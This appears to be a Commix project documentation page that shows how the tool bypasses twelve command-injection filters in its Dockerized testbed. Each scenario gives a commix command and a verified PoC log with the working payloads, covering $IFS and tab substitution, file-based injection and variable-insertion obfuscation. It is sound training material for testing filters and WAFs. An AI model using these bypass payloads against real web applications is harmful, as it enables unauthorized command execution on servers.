The following command injection filter bypass techniques are demonstrated using the official [dockerized version](https://hub.docker.com/r/commixproject/commix-testbed) of the Commix testbed. This Docker image provides a controlled environment to test various types of command injection vulnerabilities, including:
- Classic and Blind injections
- Injections through HTTP headers, cookies, JSON/XML payloads
- Obfuscated and filtered inputs

Using this testbed, researchers and security professionals can reliably reproduce bypasses and validate the effectiveness of web application firewalls (WAFs), input validation logic, and server-side filters in a safe environment. These examples showcase how Commix can automatically or manually evade common input sanitization techniques such as:

- Characters that are commonly blacklisted in shell execution (such as semicolon, pipe, or ampersand)
- Filters that only allow predefined commands
- Input fields that restrict the number of characters
- Filters that rely on encoding patterns

These scenarios help demonstrate how Commix's payload crafting, tampering techniques, and options can successfully bypass filters.

| #  | Scenario                                                                 | Blocking Mechanism Summary                                      |
|----|--------------------------------------------------------------------------|------------------------------------------------------------------|
| 1  | [lax_domain_name.php](https://github.com/commixproject/commix-testbed/blob/master/scenarios/filters/lax_domain_name.php) | Allows only letters, digits, hyphens, and dots, rejecting shell characters |
| 2  | [nested_quotes.php](https://github.com/commixproject/commix-testbed/blob/master/scenarios/filters/nested_quotes.php)   | Encloses input within several layers of quotes to complicate escaping |
| 3  | [no_space.php](https://github.com/commixproject/commix-testbed/blob/master/scenarios/filters/no_space.php)             | Strips all space characters from the input                      |
| 4  | [no_space_no_colon_no_pipe_no_ampersand.php](https://github.com/commixproject/commix-testbed/blob/master/scenarios/filters/no_space_no_colon_no_pipe_no_ampersand.php) | Removes spaces and several common shell metacharacters |
| 5  | [no_space_no_colon_no_pipe_no_ampersand_no_dollar.php](https://github.com/commixproject/commix-testbed/blob/master/scenarios/filters/no_space_no_colon_no_pipe_no_ampersand_no_dollar.php) | Same as previous but also blocks variable expansion syntax |
| 6  | [no_colon_no_pipe_no_ampersand_no_dollar.php](https://github.com/commixproject/commix-testbed/blob/master/scenarios/filters/no_colon_no_pipe_no_ampersand_no_dollar.php) | Disallows metacharacters used in shell commands but permits spacing |
| 7  | [no_white_chars.php](https://github.com/commixproject/commix-testbed/blob/master/scenarios/filters/no_white_chars.php) | Removes all whitespace characters                              |
| 8  | [no_white_chars_start_alphanum.php](https://github.com/commixproject/commix-testbed/blob/master/scenarios/filters/no_white_chars_start_alphanum.php) | Input must begin with a letter or number and contain no whitespace |
| 9  | [no_white_chars_stop_alnum.php](https://github.com/commixproject/commix-testbed/blob/master/scenarios/filters/no_white_chars_stop_alnum.php) | Input must end with a non-letter or non-number character |
| 10 | [simple_stop_alphanum.php](https://github.com/commixproject/commix-testbed/blob/master/scenarios/filters/simple_stop_alphanum.php) | Blocks inputs ending with a letter or number        |
| 11 | [simple_start_alphanum.php](https://github.com/commixproject/commix-testbed/blob/master/scenarios/filters/simple_start_alphanum.php) | Requires input to start with a letter or number; nothing after that is checked |
| 12 | [multiple_os_commands_blacklisting.php](https://github.com/commixproject/commix-testbed/blob/master/scenarios/filters/multiple_os_commands_blacklisting.php) | Detects and blocks known command names often used in exploits |


## Contents

- [1. lax_domain_name.php](#1-lax_domain_namephp)
- [2. nested_quotes.php](#2-nested_quotesphp)
- [3. no_space.php](#3-no_spacephp)
- [4. no_space_no_colon_no_pipe_no_ampersand.php](#4-no_space_no_colon_no_pipe_no_ampersandphp)
- [5. no_space_no_colon_no_pipe_no_ampersand_no_dollar.php](#5-no_space_no_colon_no_pipe_no_ampersand_no_dollarphp)
- [6. no_colon_no_pipe_no_ampersand_no_dollar.php](#6-no_colon_no_pipe_no_ampersand_no_dollarphp)
- [7. no_white_chars.php](#7-no_white_charsphp)
- [8. no_white_chars_start_alphanum.php](#8-no_white_chars_start_alphanumphp)
- [9. no_white_chars_stop_alnum.php](#9-no_white_chars_stop_alnumphp)
- [10. simple_stop_alphanum.php](#10-simple_stop_alphanumphp)
- [11. simple_start_alphanum.php](#11-simple_start_alphanumphp)
- [12. multiple_os_commands_blacklisting.php](#12-multiple_os_commands_blacklistingphp)

---

#### 1. [lax_domain_name.php](https://github.com/commixproject/commix-testbed/blob/master/scenarios/filters/lax_domain_name.php)  

**Blocking Mechanism:**  
The filter validates that the input is a valid domain name using a regex that only allows alphanumeric characters, dots, and hyphens, blocking spaces and shell special characters.  

**Blocking Mechanism Bypass:**  
Commix replaces the whole parameter value with its own random string, so a `--suffix` alone is not
enough here - the regex also anchors the *start* of the value to `\w+\.`, and the generated prefix
(e.g. `NFJ;echo...`) has no dot in it. A `--prefix` shaped like the start of a domain (e.g. `a.`) is
needed too, alongside a `--suffix` like `d.e.f` that fits the end of the pattern.

```bash  
python commix.py --url="http://commix-testbed/scenarios/filters/lax_domain_name.php" \
--data="addr=127.0.0.1" \
--prefix="a." \
--suffix="d.e.f"
```

**PoC (verified against `http://localhost:8081`):** The POST `addr` parameter is the injection point.
Running the command above with `--os-cmd="id"` appended confirms exploitation - note that the
`--suffix`-only form shown in older versions of this example no longer identifies the injection point
against the current heuristics, since the built-in random prefix has no dot for `^\w+\.` to match:

```text
[08:13:18] [info] POST parameter 'addr' appears to be injectable via results-based classic command injection technique.
  * Payload: HLGa.;echo BLJSPV$((82+33))$(echo BLJSPV)BLJSPV;d.e.f
[08:13:19] [info] Executing operating system command: 'id'.
execution output: 'uid=33(www-data) gid=33(www-data) groups=33(www-data)'
```

---

#### 2. [nested_quotes.php](https://github.com/commixproject/commix-testbed/blob/master/scenarios/filters/nested_quotes.php)  

**Blocking Mechanism:**  
The input is enclosed within multiple nested quotes, making it difficult to escape and inject commands because each quote must be properly escaped.  

**Blocking Mechanism Bypass:**  
With `--level=3`, commix crafts payloads with escaping sequences, quote terminations, or concatenations to break out of nested quotes and inject commands effectively.

```bash  
python commix.py --url="http://commix-testbed/scenarios/filters/nested_quotes.php" \
--data="addr=127.0.0.1" \
--level=3
```

**PoC (verified against `http://localhost:8081`):** The POST `addr` parameter is the injection point;
adding `--os-cmd="id"` to the command above confirms exploitation:

```text
[08:15:22] [info] POST parameter 'addr' appears to be injectable via results-based classic command injection technique.
  * Payload: XLU";echo OVHWRO$((41+22))$(echo OVHWRO)OVHWRO;"
[08:15:22] [info] Executing operating system command: 'id'.
execution output: 'uid=33(www-data) gid=33(www-data) groups=33(www-data)'
```

---

#### 3. [no_space.php](https://github.com/commixproject/commix-testbed/blob/master/scenarios/filters/no_space.php)  

**Blocking Mechanism:**  
All spaces are stripped from the input, preventing typical shell argument separation.  

**Blocking Mechanism Bypass:**  
Commix uses the `space2ifs` tamper script to replace spaces with the shell’s internal field separator `$IFS`, preserving argument separation without literal spaces.

```bash  
python commix.py --url="http://commix-testbed/scenarios/filters/no_space.php" \
--data="addr=127.0.0.1" \
--tamper="space2ifs"
```

**PoC (verified against `http://localhost:8081`):** The POST `addr` parameter is the injection point;
adding `--os-cmd="id"` to the command above confirms exploitation:

```text
[08:11:08] [info] POST parameter 'addr' appears to be injectable via results-based classic command injection technique.
  * Payload: NTT;echo${IFS}PMILFG$((97+61))$(echo${IFS}PMILFG)PMILFG;
[08:11:40] [info] Executing operating system command: 'id'.
execution output: 'uid=33(www-data) gid=33(www-data) groups=33(www-data)'
```

---

#### 4. [no_space_no_colon_no_pipe_no_ampersand.php](https://github.com/commixproject/commix-testbed/blob/master/scenarios/filters/no_space_no_colon_no_pipe_no_ampersand.php):

**Blocking Mechanism:**  
The filter removes spaces and common shell metacharacters like colon, pipe, and ampersand, blocking command chaining and argument separation.  

**Blocking Mechanism Bypass:**  
Commix uses file injection technique (`--technique=f`) to write the payload to a file and execute it, avoiding forbidden characters in input. Also, it uses `space2htab` tamper script to replace spaces with tabs, which can act as separators.

```bash  
python commix.py --url="http://commix-testbed/scenarios/filters/no_space_no_colon_no_pipe_no_ampersand.php" \
--data="addr=127.0.0.1" \
--technique=f \
--web-root="/var/www/commix-testbed.com/public_html/" \
--tamper="space2htab"
```

**PoC (verified against `http://localhost:8081`):** The POST `addr` parameter is the injection point;
adding `--os-cmd="id"` to the command above confirms exploitation:

```text
[08:13:38] [info] POST parameter 'addr' appears to be injectable via file-based blind command injection technique.
  * Payload: PRC\necho	PDCEJS	>/var/www/commix-testbed.com/public_html/PDCEJS.txt\n
[08:13:38] [info] Executing operating system command: 'id'.
execution output: 'uid=33(www-data) gid=33(www-data) groups=33(www-data)'
```

---

#### 5. [no_space_no_colon_no_pipe_no_ampersand_no_dollar.php](https://github.com/commixproject/commix-testbed/blob/master/scenarios/filters/no_space_no_colon_no_pipe_no_ampersand_no_dollar.php)  

**Blocking Mechanism:**  
Same as previous but additionally blocks the dollar sign `$`, disallowing variable expansions.  

**Blocking Mechanism Bypass:**  
Commix again uses file injection technique (`--technique=f`) and `space2htab` tamper script, avoiding the use of `$` entirely, relying on tabs instead of spaces.

```bash  
python commix.py --url="http://commix-testbed/scenarios/filters/no_space_no_colon_no_pipe_no_ampersand_no_dollar.php" \
--data="addr=127.0.0.1" \
--technique=f \
--web-root="/var/www/commix-testbed.com/public_html/" \
--tamper="space2htab"
```

**PoC (verified against `http://localhost:8081`):** The POST `addr` parameter is the injection point;
adding `--os-cmd="id"` to the command above confirms exploitation:

```text
[08:15:40] [info] POST parameter 'addr' appears to be injectable via file-based blind command injection technique.
  * Payload: UII\necho	ZPONUO	>/var/www/commix-testbed.com/public_html/ZPONUO.txt\n
[08:15:40] [info] Executing operating system command: 'id'.
execution output: 'uid=33(www-data) gid=33(www-data) groups=33(www-data)'
```

---

#### 6. [no_colon_no_pipe_no_ampersand_no_dollar.php](https://github.com/commixproject/commix-testbed/blob/master/scenarios/filters/no_colon_no_pipe_no_ampersand_no_dollar.php)  
**Blocking Mechanism:**  

Spaces are allowed but `$`, `|`, `:`, and `&` are blocked, restricting common shell operations.  

**Blocking Mechanism Bypass:**  
Commix adapts by using file injection technique (`--technique=f`) with `space2htab` tamper script to bypass these filters.

```bash  
python commix.py --url="http://commix-testbed/scenarios/filters/no_colon_no_pipe_no_ampersand_no_dollar.php" \
--data="addr=127.0.0.1" \
--technique=f \
--web-root="/var/www/commix-testbed.com/public_html/" \
--tamper="space2htab"
```

**PoC (verified against `http://localhost:8081`):** The POST `addr` parameter is the injection point;
adding `--os-cmd="id"` to the command above confirms exploitation:

```text
[08:15:58] [info] POST parameter 'addr' appears to be injectable via file-based blind command injection technique.
  * Payload: URK\necho	HJBXNU	>/var/www/commix-testbed.com/public_html/HJBXNU.txt\n
[08:15:58] [info] Executing operating system command: 'id'.
execution output: 'uid=33(www-data) gid=33(www-data) groups=33(www-data)'
```

---

#### 7. [no_white_chars.php](https://github.com/commixproject/commix-testbed/blob/master/scenarios/filters/no_white_chars.php)  

**Blocking Mechanism:**  
All whitespace characters are stripped, preventing command separation.  

**Blocking Mechanism Bypass:**  
Commix uses the `space2ifs` tamper to replace spaces with `$IFS`. Because `$IFS` expands to whitespace in shells, this effectively restores the necessary command separators without using literal whitespace characters.

```bash  
python commix.py --url="http://commix-testbed/scenarios/filters/no_white_chars.php" \
--data="addr=127.0.0.1" \
--tamper="space2ifs"
```

**PoC (verified against `http://localhost:8081`):** The POST `addr` parameter is the injection point;
adding `--os-cmd="id"` to the command above confirms exploitation:

```text
[08:16:12] [info] POST parameter 'addr' appears to be injectable via results-based classic command injection technique.
  * Payload: KIX;echo${IFS}LZGOAF$((72+40))$(echo${IFS}LZGOAF)LZGOAF;
[08:16:12] [info] Executing operating system command: 'id'.
execution output: 'uid=33(www-data) gid=33(www-data) groups=33(www-data)'
```

---

#### 8. [no_white_chars_start_alphanum.php](https://github.com/commixproject/commix-testbed/blob/master/scenarios/filters/no_white_chars_start_alphanum.php)  

**Blocking Mechanism:**  
Input must start with an alphanumeric character and no spaces are allowed.  

**Blocking Mechanism Bypass:**  
Commix crafts payloads that start with an alphanumeric character to comply with the filter, while replacing spaces with `$IFS` using `space2ifs`tamper script, thus bypassing the whitespace restriction.

```bash  
python commix.py --url="http://commix-testbed/scenarios/filters/no_white_chars_start_alphanum.php" \
--data="addr=127.0.0.1" \
--tamper="space2ifs"
```

**PoC (verified against `http://localhost:8081`):** The POST `addr` parameter is the injection point;
adding `--os-cmd="id"` to the command above confirms exploitation:

```text
[08:16:24] [info] POST parameter 'addr' appears to be injectable via results-based classic command injection technique.
  * Payload: WMB;echo${IFS}IDFFAR$((99+76))$(echo${IFS}IDFFAR)IDFFAR;
[08:16:24] [info] Executing operating system command: 'id'.
execution output: 'uid=33(www-data) gid=33(www-data) groups=33(www-data)'
```

---

#### 9. [no_white_chars_stop_alnum.php](https://github.com/commixproject/commix-testbed/blob/master/scenarios/filters/no_white_chars_stop_alnum.php)  

**Blocking Mechanism:**  
Input must end with a non-alphanumeric character and spaces are disallowed.  

**Blocking Mechanism Bypass:**  
Commix generates payloads that respect the non-alphanumeric end character constraint, appending safe suffixes such as punctuation. Spaces are replaced with `$IFS` (via `space2ifs` tamper script) to circumvent whitespace filtering.

```bash  
python commix.py --url="http://commix-testbed/scenarios/filters/no_white_chars_stop_alnum.php" \
--data="addr=127.0.0.1" \
--tamper="space2ifs"
```

**PoC (verified against `http://localhost:8081`):** The POST `addr` parameter is the injection point;
adding `--os-cmd="id"` to the command above confirms exploitation:

```text
[08:16:35] [info] POST parameter 'addr' appears to be injectable via results-based classic command injection technique.
  * Payload: KZX|echo${IFS}RPMAIR$((48+89))$(echo${IFS}RPMAIR)RPMAIR
[08:16:35] [info] Executing operating system command: 'id'.
execution output: 'uid=33(www-data) gid=33(www-data) groups=33(www-data)'
```

---

#### 10. [simple_stop_alphanum.php](https://github.com/commixproject/commix-testbed/blob/master/scenarios/filters/simple_stop_alphanum.php)  

**Blocking Mechanism:**  
Input ending with alphanumeric characters is blocked, preventing common payload suffixes.  

**Blocking Mechanism Bypass:**  
Commix appends non-alphanumeric suffixes (like semicolon `;` or whitespace) to the payload to pass the filter while preserving execution.

```bash  
python commix.py --url="http://commix-testbed/scenarios/filters/simple_stop_alphanum.php" \
--data="addr=127.0.0.1"
```

**PoC (verified against `http://localhost:8081`):** The POST `addr` parameter is the injection point;
adding `--os-cmd="id"` to the command above confirms exploitation:

```text
[08:16:50] [info] POST parameter 'addr' appears to be injectable via results-based classic command injection technique.
  * Payload: MOM|echo VNGUBN$((34+55))$(echo VNGUBN)VNGUBN
[08:16:50] [info] Executing operating system command: 'id'.
execution output: 'uid=33(www-data) gid=33(www-data) groups=33(www-data)'
```

---

#### 11. [simple_start_alphanum.php](https://github.com/commixproject/commix-testbed/blob/master/scenarios/filters/simple_start_alphanum.php)

**Blocking Mechanism:**  
The value only has to *begin* with a word character (`/^\w+/`); nothing past that first run of
alphanumerics is checked at all.

**Blocking Mechanism Bypass:**  
Commix's random alphanumeric junk string already satisfies the anchor on its own, so nothing extra
is needed here - anything appended after it (the separator and the real command) goes straight
through unchecked.

```bash  
python commix.py --url="http://commix-testbed/scenarios/filters/simple_start_alphanum.php" \
--data="addr=127.0.0.1"
```

**PoC (verified against `http://localhost:8081`):** The POST `addr` parameter is the injection point;
adding `--os-cmd="id"` to the command above confirms exploitation:

```text
[08:17:01] [info] POST parameter 'addr' appears to be injectable via results-based classic command injection technique.
  * Payload: GHC;echo GOXGKE$((56+39))$(echo GOXGKE)GOXGKE;
[08:17:01] [info] Executing operating system command: 'id'.
execution output: 'uid=33(www-data) gid=33(www-data) groups=33(www-data)'
```

---

#### 12. [multiple_os_commands_blacklisting.php](https://github.com/commixproject/commix-testbed/blob/master/scenarios/filters/multiple_os_commands_blacklisting.php)  
This filter attempts to block known command names (like `echo`,`powershell`,`nc`,`whoami`, etc.) by inspecting keywords. Commix applies the `uninitializedvariable` tamper, which inserts uninitialized shell variables (e.g., `${AB}`, `${TB}` etc) between characters, obfuscating the command in a way that bypasses keyword detection while remaining syntactically valid to the shell.

```bash  
python commix.py --url="http://commix-testbed/scenarios/filters/multiple_os_commands_blacklisting.php" \
--data="addr=127.0.0.1" \
--tamper="uninitializedvariable"
```

**PoC (verified against `http://localhost:8081`):** The POST `addr` parameter is the injection point;
adding `--os-cmd="id"` to the command above confirms exploitation:

```text
[08:17:12] [info] POST parameter 'addr' appears to be injectable via results-based classic command injection technique.
  * Payload: ${GP}Z${GP}Q${GP}J;${GP}ec${GP}h${GP}o ${GP}F${GP}U${GP}F${GP}U${GP}I${GP}Q$((91+88))$(${GP}ec${GP}h${GP}o ${GP}F${GP}U${GP}F${GP}U${GP}I${GP}Q)${GP}F${GP}U${GP}F${GP}U${GP}I${GP}Q;
[08:17:12] [info] Executing operating system command: 'id'.
execution output: 'uid=33(www-data) gid=33(www-data) groups=33(www-data)'
```